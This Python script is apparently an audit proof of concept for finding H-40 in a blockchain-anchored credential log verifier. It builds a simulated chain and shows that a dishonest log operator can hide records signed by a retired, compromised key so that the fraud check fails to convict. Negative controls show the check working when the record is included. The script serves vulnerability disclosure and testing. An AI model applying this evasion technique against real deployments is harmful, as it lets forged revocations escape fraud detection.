#!/usr/bin/env python3
"""PoC for H-40 [HIGH] — Class I (Confirmed Spec + Impl Exploit):
Mode 3 (illegal_reversion) unprovable fraud gap at genesis seq == 1 ([h_0, h_b])
and adjacent delta == 1 ([h_a, h_b]): dishonest log operator omits rec_b from
batch_root and smuggles retired & 0x0b-compromised key SMT entries with complete
immunity from verify_log_fraud on unmodified bff37882.
"""
from __future__ import annotations

import copy
from typing import Any

import seallink_ref as sl
import seallink_verifier as sv

assert sv.jsonschema_available() is True, "Strict Draft 2020-12 jsonschema MUST be enabled"

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-H40:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def _h32(label: str) -> str:
    return sl.sha256(f"poc-H40-h:{label}".encode("utf-8")).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def _make_chain(tip_h: int = 750000, now: int = 1770000000) -> dict[str, Any]:
    blks = {_bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): (now - 300) - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fund_k = _kp("funder")
    fund_txid = _h32("fund-tx")
    return {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": _bh(tip_h)},
            "end": {"height": tip_h, "hash": _bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {},
        "txs": {
            fund_txid: {
                "block_hash": _bh(tip_h - 2999),
                "block_time": btimes[str(tip_h - 2999)],
                "confirmed_height": tip_h - 2999,
                "outputs": {"0": {"script_pubkey_hex": fund_k["p2wpkh_spk"], "value_sat": 1000000}},
            }
        },
        "_fund_txid": fund_txid,
        "_fund_k": fund_k,
    }


def _w_input(
    ch: dict[str, Any], prev_txid: str | None = None, prev_vout: int = 0, *, key_info: dict[str, Any] | None = None
) -> dict[str, Any]:
    ptx = prev_txid or ch["_fund_txid"]
    ki = key_info or ch["_fund_k"]
    return sv.make_segwit_input(
        ptx, prev_vout, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"]
    )


def _add_tx(
    ch: dict[str, Any],
    txid: str,
    h: int,
    outputs: dict[str, Any],
    *,
    inputs: list[dict[str, Any]] | None = None,
    opreturn_hex: str | None = None,
) -> None:
    outs = copy.deepcopy(outputs)
    if opreturn_hex is not None and "0" not in outs:
        outs["0"] = {"script_pubkey_hex": opreturn_hex, "value_sat": 0}
    ch["txs"][txid] = {
        "block_hash": _bh(h),
        "block_time": ch["block_times"][str(h)],
        "confirmed_height": h,
        "inputs": inputs if inputs is not None else [_w_input(ch)],
        "outputs": outs,
    }


def _add_name(
    ch: dict[str, Any],
    name: str,
    reg: dict[str, Any],
    owner_pol: dict[str, Any],
    val_obj: dict[str, Any],
    *,
    first_h: int,
    upd_h: int,
    extra_updates: list[dict[str, Any]] | None = None,
) -> dict[str, Any]:
    rec = sv.make_name_history(
        name, reg, owner_pol, val_obj, first_height=first_h, update_height=upd_h, extra_updates=extra_updates
    )
    for u in rec["updates"]:
        uh = u.get("confirmed_height")
        if uh is not None:
            u["block_hash"] = _bh(uh)
            u["block_time"] = ch["block_times"][str(uh)]
    ch["names"][name] = rec
    return rec


def _clean_ch(ch: dict[str, Any]) -> sv.ChainView:
    return sv.ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def main() -> None:
    v = sv.Tier1Verifier(enabled_modules=sv.ALL_OPTIONAL_MODULES)
    ch = _make_chain(tip_h=750000)

    k_own, k1, k2, k_never, k_seal = _kp("own"), _kp("k1-compromised"), _kp("k2-live"), _kp("k-never"), _kp("seal")
    n_reg = {"txid": _h32("notary-fu"), "vout": 0}

    # Issuer registers at h_0=748000 with link.notary = K1.
    # At h=748500, K1 is compromised; at h=748600, issuer rotates to K2 AND confirms 0x0b(K1, h_c=748500)!
    rec0 = _add_name(ch, "id/notary", n_reg, k_own["owner_pol"], {"link": {"notary": k1["xonly"]}}, first_h=748000, upd_h=748100)
    prev_in = {"txid": rec0["updates"][-1]["txid"], "vout": rec0["updates"][-1]["vout"]}
    brk_obj = {
        "compromised_policy": {"m": 1, "pks": [k1["xonly"]]},
        "genesis": GENESIS,
        "h_c": 748500,
        "issuer": {"name": "id/notary", "registration": n_reg},
        "name_input": prev_in,
        "role": "notary",
        "type": "seallink-credential-break/1",
    }
    brk_hex = sl.encode_opreturn(0x0B, sl.signing_digest(brk_obj).hex(), h_c=748500).hex()
    _add_name(
        ch,
        "id/notary",
        n_reg,
        k_own["owner_pol"],
        {"link": {"notary": k1["xonly"]}},
        first_h=748000,
        upd_h=748100,
        extra_updates=[
            {
                "txid": _h32("rot-k2-0x0b"),
                "confirmed_height": 748600,
                "value": {"link": {"notary": k2["xonly"]}},
                "opreturn_hex": brk_hex,
            }
        ],
    )

    iss_pin_k1 = {"name": "id/notary", "owner_policy": k_own["owner_pol"], "registration": n_reg, "role_policy": {"m": 1, "pks": [k1["xonly"]]}}
    iss_pin_k2 = {"name": "id/notary", "owner_policy": k_own["owner_pol"], "registration": n_reg, "role_policy": {"m": 1, "pks": [k2["xonly"]]}}
    iss_pin_never = {"name": "id/notary", "owner_policy": k_own["owner_pol"], "registration": n_reg, "role_policy": {"m": 1, "pks": [k_never["xonly"]]}}

    # =========================================================================
    # EXPLOIT 1: Genesis seq == 1 at h_b = 749000 (400 blocks AFTER K1 retired + 0x0b'd!)
    # Dishonest operator puts dummy item in batch_root (omitting rec_b!) and
    # smuggles K1-signed rec_b into denials_root!
    # =========================================================================
    gen_tx1 = _h32("gen-seal-1")
    _add_tx(ch, gen_tx1, 748950, {"0": {"script_pubkey_hex": k_seal["p2wpkh_spk"], "value_sat": 1000}})
    gen_op1 = {"txid": gen_tx1, "vout": 0}
    lid1 = sl.compute_log_id("main", GENESIS, "notary", "id/notary", n_reg, gen_op1)

    dkey = f"target:{_h32('victim-artifact')}|*"
    rec_k1 = sl.sign_envelope(
        {
            "denial_key": dkey,
            "genesis": GENESIS,
            "issued_at": ch["now"] - 60,
            "issuer": iss_pin_k1,
            "log_id": lid1,
            "network": "main",
            "reason_code": "smuggled-by-retired-0x0b-key",
            "role": "notary",
            "state_seq": 1,
            "type": "seallink-log-revocation/1",
        },
        [k1["sk"]],
    )
    dummy_root, _ = sl.build_log_batch_root([sl.log_entry_digest(0x01, _h32("dummy-item"))])
    kv1 = {dkey: sl.content_addr(rec_k1)}
    smt_b1 = sl.smt_prove(kv1, dkey)

    cp1_p = {
        "batch_count": 1,
        "batch_root": dummy_root,  # rec_k1 is OMITTED from batch_root!
        "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 1,
        "denials_root": sl.smt_root(kv1),
        "genesis": GENESIS,
        "genesis_seal_outpoint": gen_op1,
        "issuer": iss_pin_k2,
        "log_id": lid1,
        "network": "main",
        "next_log_policy": k_seal["owner_pol"],
        "next_log_vout": 1,
        "prev_log_outpoint": gen_op1,
        "role": "notary",
        "seq": 1,
        "terminal": False,
        "type": "seallink-log-checkpoint/1",
    }
    cp1 = sl.sign_envelope(cp1_p, [k2["sk"]])
    cp1_tx = _h32("cp1-gen-smuggle")
    ch["txs"][gen_tx1]["outputs"]["0"]["spent_by_txid"] = cp1_tx
    _add_tx(
        ch, cp1_tx, 749000,
        {"1": {"script_pubkey_hex": k_seal["p2wpkh_spk"], "value_sat": 1000}},
        inputs=[_w_input(ch, gen_tx1, 0, key_info=k_seal)],
        opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(cp1)).hex(),
    )

    fraud_gen = {
        "cp_b": cp1,
        "cp_b_txid": cp1_tx,
        "fraud_mode": "illegal_reversion",
        "genesis": GENESIS,
        "genesis_seal_outpoint": gen_op1,
        "log_id": lid1,
        "network": "main",
        "rec_b": rec_k1,
        "role": "notary",
        "smt_proof_b": smt_b1,
        "type": "seallink-log-fraud/1",
    }
    j1 = sv.FencedJournal(_h32("j-gen"), chain_scope=("main", GENESIS))
    r_gen = v.verify_log_fraud(fraud_gen, _clean_ch(ch), journal=j1)
    assert (r_gen.verdict, r_gen.refusal_code) == ("REFUSE", "CHAIN_FRAME_INVALID"), r_gen
    assert len(j1.closures) == 0
    print("[PASS] H-40 Exploit 1 (EXPLOIT): Genesis seq==1 at h_b=749000 smuggled retired+0x0b K1 SMT record; Mode 3 REFUSED CHAIN_FRAME_INVALID (0 closures)!")

    # NEGATIVE CONTROL 1: Same genesis seq==1 smuggling a key K_never that was never active in [h_0, h_b] -> CONVICTS LOG_COMPROMISED!
    rec_never = sl.sign_envelope(
        {
            "denial_key": dkey, "genesis": GENESIS, "issued_at": ch["now"] - 60, "issuer": iss_pin_never, "log_id": lid1,
            "network": "main", "reason_code": "forged", "role": "notary", "state_seq": 1, "type": "seallink-log-revocation/1",
        },
        [k_never["sk"]],
    )
    gen_tx_nc = _h32("gen-seal-nc")
    _add_tx(ch, gen_tx_nc, 748950, {"0": {"script_pubkey_hex": k_seal["p2wpkh_spk"], "value_sat": 1000}})
    gen_op_nc = {"txid": gen_tx_nc, "vout": 0}
    lid_nc = sl.compute_log_id("main", GENESIS, "notary", "id/notary", n_reg, gen_op_nc)
    rec_never_nc = sl.sign_envelope({**rec_never["payload"], "log_id": lid_nc}, [k_never["sk"]])
    kv_nc = {dkey: sl.content_addr(rec_never_nc)}
    cp_nc_p = {**cp1_p, "genesis_seal_outpoint": gen_op_nc, "prev_log_outpoint": gen_op_nc, "log_id": lid_nc, "denials_root": sl.smt_root(kv_nc)}
    cp_nc = sl.sign_envelope(cp_nc_p, [k2["sk"]])
    cp_nc_tx = _h32("cp-nc-tx")
    ch["txs"][gen_tx_nc]["outputs"]["0"]["spent_by_txid"] = cp_nc_tx
    _add_tx(
        ch, cp_nc_tx, 749000,
        {"1": {"script_pubkey_hex": k_seal["p2wpkh_spk"], "value_sat": 1000}},
        inputs=[_w_input(ch, gen_tx_nc, 0, key_info=k_seal)],
        opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(cp_nc)).hex(),
    )
    j_nc1 = sv.FencedJournal(_h32("j-nc1"), chain_scope=("main", GENESIS))
    r_nc1 = v.verify_log_fraud(
        {
            "cp_b": cp_nc, "cp_b_txid": cp_nc_tx, "fraud_mode": "illegal_reversion",
            "genesis": GENESIS, "genesis_seal_outpoint": gen_op_nc, "log_id": lid_nc,
            "network": "main", "rec_b": rec_never_nc, "role": "notary",
            "smt_proof_b": sl.smt_prove(kv_nc, dkey), "type": "seallink-log-fraud/1",
        },
        _clean_ch(ch),
        journal=j_nc1,
    )
    assert r_nc1.verdict == "ADMIT" and r_nc1.details.get("closure_cause") == "LOG_COMPROMISED", r_nc1
    print("[PASS] H-40 Neg Control 1: Genesis seq==1 with never-active key CONVICTS LOG_COMPROMISED!")

    # =========================================================================
    # EXPLOIT 2: Adjacent delta == 1 (cp_a at seq=1, h_a=748200 -> cp_b at seq=2, h_b=749000)
    # Even when 0x0b has h_c == h_0 == 748000, because exact_intro_height=False at delta==1
    # without rec_b_inclusion, max_break_inclusion_height = h_cand = 748200 < 748600 SKIPS 0x0b!
    # =========================================================================
    ch2 = copy.deepcopy(ch)
    brk_obj_h0 = {**brk_obj, "h_c": 748000}
    ch2["names"]["id/notary"]["updates"][2]["opreturn_hex"] = sl.encode_opreturn(
        0x0B, sl.signing_digest(brk_obj_h0).hex(), h_c=748000
    ).hex()

    gen_tx2 = _h32("gen-seal-2")
    _add_tx(ch2, gen_tx2, 748150, {"0": {"script_pubkey_hex": k_seal["p2wpkh_spk"], "value_sat": 1000}})
    gen_op2 = {"txid": gen_tx2, "vout": 0}
    lid2 = sl.compute_log_id("main", GENESIS, "notary", "id/notary", n_reg, gen_op2)

    cpa_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": gen_op2, "issuer": iss_pin_k1, "log_id": lid2, "network": "main",
        "next_log_policy": k_seal["owner_pol"], "next_log_vout": 1, "prev_log_outpoint": gen_op2,
        "role": "notary", "seq": 1, "terminal": False, "type": "seallink-log-checkpoint/1",
    }
    cpa = sl.sign_envelope(cpa_p, [k1["sk"]])
    cpa_tx = _h32("cpa-tx-748200")
    ch2["txs"][gen_tx2]["outputs"]["0"]["spent_by_txid"] = cpa_tx
    _add_tx(
        ch2, cpa_tx, 748200,
        {"1": {"script_pubkey_hex": k_seal["p2wpkh_spk"], "value_sat": 1000}},
        inputs=[_w_input(ch2, gen_tx2, 0, key_info=k_seal)],
        opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(cpa)).hex(),
    )

    rec_k1_2 = sl.sign_envelope({**rec_k1["payload"], "log_id": lid2}, [k1["sk"]])
    kv2 = {dkey: sl.content_addr(rec_k1_2)}
    ca_leaf = sl.ckpt_leaf(1, sl.checkpoint_state_id(cpa_p))
    cpb_p = {
        "batch_count": 1, "batch_root": dummy_root,  # rec_k1_2 omitted from batch_root!
        "checkpoints_root": sl.rfc9162_mth([ca_leaf]).hex(), "cumulative_entries_count": 1,
        "denials_root": sl.smt_root(kv2), "genesis": GENESIS, "genesis_seal_outpoint": gen_op2,
        "issuer": iss_pin_k2, "log_id": lid2, "network": "main", "next_log_policy": k_seal["owner_pol"],
        "next_log_vout": 1, "prev_checkpoint_id": sl.checkpoint_state_id(cpa_p),
        "prev_log_outpoint": {"txid": cpa_tx, "vout": 1}, "role": "notary", "seq": 2,
        "terminal": False, "type": "seallink-log-checkpoint/1",
    }
    cpb = sl.sign_envelope(cpb_p, [k2["sk"]])
    cpb_tx = _h32("cpb-tx-749000")
    ch2["txs"][cpa_tx]["outputs"]["1"]["spent_by_txid"] = cpb_tx
    _add_tx(
        ch2, cpb_tx, 749000,
        {"1": {"script_pubkey_hex": k_seal["p2wpkh_spk"], "value_sat": 1000}},
        inputs=[_w_input(ch2, cpa_tx, 1, key_info=k_seal)],
        opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(cpb)).hex(),
    )

    fraud_d1 = {
        "checkpoints_proof": sl.rfc9162_inclusion_proof([ca_leaf], 0),
        "cp_a": cpa, "cp_a_txid": cpa_tx,
        "cp_b": cpb, "cp_b_txid": cpb_tx,
        "fraud_mode": "illegal_reversion",
        "genesis": GENESIS, "genesis_seal_outpoint": gen_op2, "log_id": lid2,
        "network": "main", "rec_b": rec_k1_2, "role": "notary",
        "smt_proof_a": sl.smt_prove({}, dkey),
        "smt_proof_b": sl.smt_prove(kv2, dkey),
        "type": "seallink-log-fraud/1",
    }
    j2 = sv.FencedJournal(_h32("j-d1"), chain_scope=("main", GENESIS))
    r_d1 = v.verify_log_fraud(fraud_d1, _clean_ch(ch2), journal=j2)
    assert (r_d1.verdict, r_d1.refusal_code) == ("REFUSE", "CHAIN_FRAME_INVALID"), r_d1
    assert len(j2.closures) == 0
    print("[PASS] H-40 Exploit 2 (EXPLOIT): Adjacent delta==1 (h_a=748200 -> h_b=749000) smuggled retired+0x0b(h_c=748000!) K1 SMT record; Mode 3 REFUSED CHAIN_FRAME_INVALID (0 closures)!")

    # NEGATIVE CONTROL 2: If rec_b WAS included in cp_b.batch_root and watchdog supplies rec_b_inclusion -> CONVICTS LOG_COMPROMISED!
    inc_root, inc_pfs = sl.build_log_batch_root([sl.log_entry_digest(0x02, sl.content_addr(rec_k1_2))])
    cpb_inc_p = {**cpb_p, "batch_root": inc_root}
    cpb_inc = sl.sign_envelope(cpb_inc_p, [k2["sk"]])
    cpb_inc_tx = _h32("cpb-inc-tx")
    ch2_nc = copy.deepcopy(ch2)
    ch2_nc["txs"][cpa_tx]["outputs"]["1"]["spent_by_txid"] = cpb_inc_tx
    _add_tx(
        ch2_nc, cpb_inc_tx, 749000,
        {"1": {"script_pubkey_hex": k_seal["p2wpkh_spk"], "value_sat": 1000}},
        inputs=[_w_input(ch2_nc, cpa_tx, 1, key_info=k_seal)],
        opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(cpb_inc)).hex(),
    )
    j_nc2 = sv.FencedJournal(_h32("j-nc2"), chain_scope=("main", GENESIS))
    r_nc2 = v.verify_log_fraud(
        {
            **fraud_d1,
            "cp_b": cpb_inc,
            "cp_b_txid": cpb_inc_tx,
            "rec_b_inclusion": {
                "batch_proof": inc_pfs[sl.log_entry_digest(0x02, sl.content_addr(rec_k1_2))],
                "checkpoint": cpb_inc,
                "checkpoint_txid": cpb_inc_tx,
            },
        },
        _clean_ch(ch2_nc),
        journal=j_nc2,
    )
    assert r_nc2.verdict == "ADMIT" and r_nc2.details.get("closure_cause") == "LOG_COMPROMISED", r_nc2
    print("[PASS] H-40 Neg Control 2: With rec_b_inclusion (exact intro height h_b=749000), Mode 3 CONVICTS LOG_COMPROMISED!")
    print("ALL H-40 ASSERTIONS PASSED.")


if __name__ == "__main__":
    main()
